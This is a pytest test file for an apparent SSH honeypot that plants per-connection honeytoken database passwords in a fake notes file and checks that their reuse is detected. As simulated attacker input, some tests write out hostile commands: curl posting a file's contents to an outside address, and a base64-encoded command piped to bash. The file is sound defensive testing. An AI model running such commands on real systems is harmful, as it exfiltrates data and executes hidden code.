"""One password per connection in the trap's note (docs/SPEC.md §11 M7c): a use on another
connection names the connection whose note was read."""

from __future__ import annotations

import base64
import re
import time

import asyncssh
import pytest

from mirage import honeytokens
from mirage.config import TrapConfig
from mirage.engine.router import Engine
from mirage.models import EventId, ShellContext
from mirage.persona.loader import load_persona
from tests.conftest import PERSONA_DIR, wait_for_event
from tests.test_ssh_server import host_key_dir, make_honeypot  # noqa: F401 - fixtures

ON = TrapConfig(enabled=True)
NOTES = "/home/deploy/notes.txt"
SECRET = "s" * 24


@pytest.fixture(scope="module")
def persona():
    return load_persona(PERSONA_DIR)


def shell(engine, connection, mode="exec"):
    ctx = ShellContext("root", mode, "198.51.100.7", 40000, "127.0.0.1", connection=connection)
    return engine.open_shell(ctx)


def of(result, eventid):
    return [f for e, f in result.events if e == eventid]


def login(password, sql="select 1"):
    return f"mysql -u shop_maint -p'{password}' shopfront -e '{sql}'"


# --- the passwords -------------------------------------------------------------------


def test_a_password_looks_like_the_others_and_names_its_note():
    made = {honeytokens.new_note_password(SECRET) for _ in range(500)}
    assert len(made) == 500
    ids = {honeytokens.note_id(SECRET, p) for p in made}
    assert len(ids) == 500 and all(re.fullmatch(r"[0-9a-f]{16}", i) for i in ids)
    assert all(honeytokens.KINDS["db_password"][1].match(p) for p in made)
    assert not any(note in password for note in ids for password in made)


def test_only_the_installation_can_make_one():
    password = honeytokens.new_note_password(SECRET)
    assert honeytokens.note_id("t" * 24, password) is None
    assert honeytokens.note_id("", password) is None
    raw = bytearray(base64.urlsafe_b64decode(password))
    for index in range(len(raw)):  # every changed bit is refused
        raw[index] ^= 1
        assert honeytokens.note_id(SECRET, base64.urlsafe_b64encode(raw).decode()) is None
        raw[index] ^= 1
    for other in ("", password[:-1], password + "A", password[:-1] + "\u00e9", "x" * 24):
        assert honeytokens.note_id(SECRET, other) is None


def test_found_attached_to_other_text_and_in_linear_time():
    one, two = (honeytokens.new_note_password(SECRET) for _ in range(2))
    text = f"mysql -p{one} x_{two}-y"
    assert set(honeytokens.find_notes(SECRET, text).values()) == {one, two}
    start = time.perf_counter()
    assert honeytokens.find_notes(SECRET, "a" * 1_000_000) == {}
    assert time.perf_counter() - start < 1


def test_a_search_is_bounded():
    many = "".join(honeytokens.new_note_password(SECRET) for _ in range(40))
    assert len(honeytokens.find_notes(SECRET, many)) == honeytokens.MAX_NOTES_FOUND
    start = time.perf_counter()
    for _ in range(100):
        honeytokens.find_notes(SECRET, "a" * 1024)
    assert time.perf_counter() - start < 2  # 100 full lines: about 0.2 s


def test_an_upgrade_gets_a_new_key(tmp_path):
    """Before M7c every note gave trap_db's value: it must not be the key."""
    path = tmp_path / "honeytokens.json"
    old = {"mysql_debian": "debian_cnf", "db_shopfront": "db_password",
           "shop_api_key": "api_key", "trap_db": "db_password"}  # fmt: skip
    shown = honeytokens.load_or_create(path, old)["trap_db"]
    persona = load_persona(PERSONA_DIR, lambda wanted: honeytokens.load_or_create(path, wanted))
    assert persona.honeytoken("trap_db").value == shown != persona.note_secret


# --- in the engine -------------------------------------------------------------------


async def test_connections_get_different_passwords_and_one_size(persona):
    engine = Engine(persona, trap_config=ON)
    sizes, passwords = set(), set()
    for n in range(20):
        result = await shell(engine, f"c{n}").run(f"cat {NOTES}")
        (found,) = honeytokens.find_notes(persona.note_secret, result.stdout).items()
        (shown,) = of(result, EventId.TRAP_SHOWN)
        assert shown["note"] == found[0] and found[1] not in repr(shown)
        passwords.add(found[1])
        counted = await shell(engine, f"c{n}").run(f"wc {NOTES}; ls -l {NOTES}")
        sizes.add(counted.stdout)
    assert len(passwords) == 20 and len(sizes) == 1


async def test_the_banner_and_the_file_of_a_connection_agree(persona):
    engine = Engine(persona, trap_config=ON)
    one = shell(engine, "c1", mode="login")
    banner = honeytokens.find_notes(persona.note_secret, one.motd())
    text = (await shell(engine, "c1").run(f"cat {NOTES}")).stdout
    assert banner == honeytokens.find_notes(persona.note_secret, text) and len(banner) == 1


@pytest.mark.parametrize("restarted", [False, True])
async def test_used_on_another_connection(persona, restarted):
    engine = Engine(persona, trap_config=ON)
    read = await shell(engine, "a").run(f"cat {NOTES}")
    ((note, password),) = honeytokens.find_notes(persona.note_secret, read.stdout).items()
    if restarted:  # nothing about the note is kept in memory
        engine = Engine(persona, trap_config=ON)
    other = shell(engine, "b", mode="login")
    other.motd()  # b saw a note of its own
    result = await other.run(login(password, "show tables"))
    assert "customers" in result.stdout
    (used,) = of(result, EventId.HONEYTOKEN_TRIGGERED)
    assert used["token"] == "trap_db" and used["note"] == note and used["accepted"] is True
    (followed,) = of(result, EventId.TRAP_FOLLOWED)
    assert followed["note"] == note != other.state.trap.note
    assert followed["seconds"] is None and followed["variant"] is None
    assert of(await other.run(login(password)), EventId.TRAP_FOLLOWED) == []  # once
    own = await other.run(login(other.state.trap.password))
    (followed,) = of(own, EventId.TRAP_FOLLOWED)
    assert followed["note"] == other.state.trap.note and followed["variant"]
    assert password not in repr(result.events) + repr(own.events)


async def test_a_made_up_or_the_secret_password_is_refused(persona):
    engine = Engine(persona, trap_config=ON)
    for password in (persona.note_secret, honeytokens.new_note_password("x" * 24)):
        result = await shell(engine, "b").run(login(password))
        assert "ERROR 1045 (28000)" in "".join(t for _, t in result.chunks)
        assert result.events == ()


async def test_another_connections_password_given_to_a_program(persona):
    engine = Engine(persona, trap_config=ON)
    password = engine.trap_seen("a").password
    result = await shell(engine, "b").run(f"curl -u shop_maint:{password} http://198.51.100.9/")
    (used,) = of(result, EventId.HONEYTOKEN_TRIGGERED)
    assert used["how"] == "command" and used["program"] == "curl"
    assert len(of(result, EventId.TRAP_FOLLOWED)) == 1
    later = await shell(engine, "c", mode="login").run(f"P={password}")
    assert of(later, EventId.HONEYTOKEN_TRIGGERED)[0]["how"] == "command_line"


async def test_the_password_of_a_trap_before_m7c_is_a_rejected_use(persona):
    old = persona.honeytoken("trap_db").value
    result = await shell(Engine(persona, trap_config=ON), "b").run(login(old))
    (used,) = of(result, EventId.HONEYTOKEN_TRIGGERED)
    assert used["accepted"] is False and "note" not in used
    assert of(result, EventId.TRAP_FOLLOWED) == []


@pytest.mark.parametrize("form", ["halves", "base64"])
async def test_a_password_put_together_in_the_line(persona, form):
    engine = Engine(persona, trap_config=ON)
    password = engine.trap_seen("a").password
    line = f"A={password[:12]}; B={password[12:]}; curl -u x:$A$B http://198.51.100.9/"
    if form == "base64":
        code = base64.b64encode(f"curl -u x:{password} http://198.51.100.9/".encode()).decode()
        line = f"echo {code} | base64 -d | bash"
    (used,) = of(await shell(engine, "b").run(line), EventId.HONEYTOKEN_TRIGGERED)
    assert used["note"] == engine.trap_seen("a").note and used["program"] == "curl"


async def test_using_one_note_is_not_using_the_one_only_read(persona):
    engine = Engine(persona, trap_config=ON)
    other = engine.trap_seen("a")
    url = "http://198.51.100.9/"
    line = f'curl -u x:{other.password} {url}; curl -d "$(cat {NOTES})" {url}'
    result = await shell(engine, "b").run(line)
    assert [f["note"] for f in of(result, EventId.HONEYTOKEN_TRIGGERED)] == [other.note]
    assert other.password not in repr(other)


async def test_many_notes_are_bounded(persona):
    engine = Engine(persona, trap_config=ON)
    one = shell(engine, "a", mode="login")
    one.motd()
    followed = 0
    for _ in range(60):
        password = honeytokens.new_note_password(persona.note_secret)
        followed += len(of(await one.run(login(password)), EventId.TRAP_FOLLOWED))
    assert followed == 16 and len(one.state.trap_notes) == 32
    assert one.state.trap.password in one.state.trap_notes.values()  # its own is kept


async def test_as_an_ssh_password(make_honeypot):  # noqa: F811
    hp, log = await make_honeypot(engine=True, trap={"enabled": True})
    password = honeytokens.new_note_password(hp.persona.note_secret)
    with pytest.raises((asyncssh.PermissionDenied, asyncssh.ConnectionLost)):
        await asyncssh.connect(
            "127.0.0.1", hp.port, username="shop_maint", password=password,
            known_hosts=None, client_keys=None, config=None,
        )  # fmt: skip
    event = await wait_for_event(log, "mirage.honeytoken.triggered")
    assert event["note"] == honeytokens.note_id(hp.persona.note_secret, password)
    assert event["how"] == "ssh_login" and event["accepted"] is False
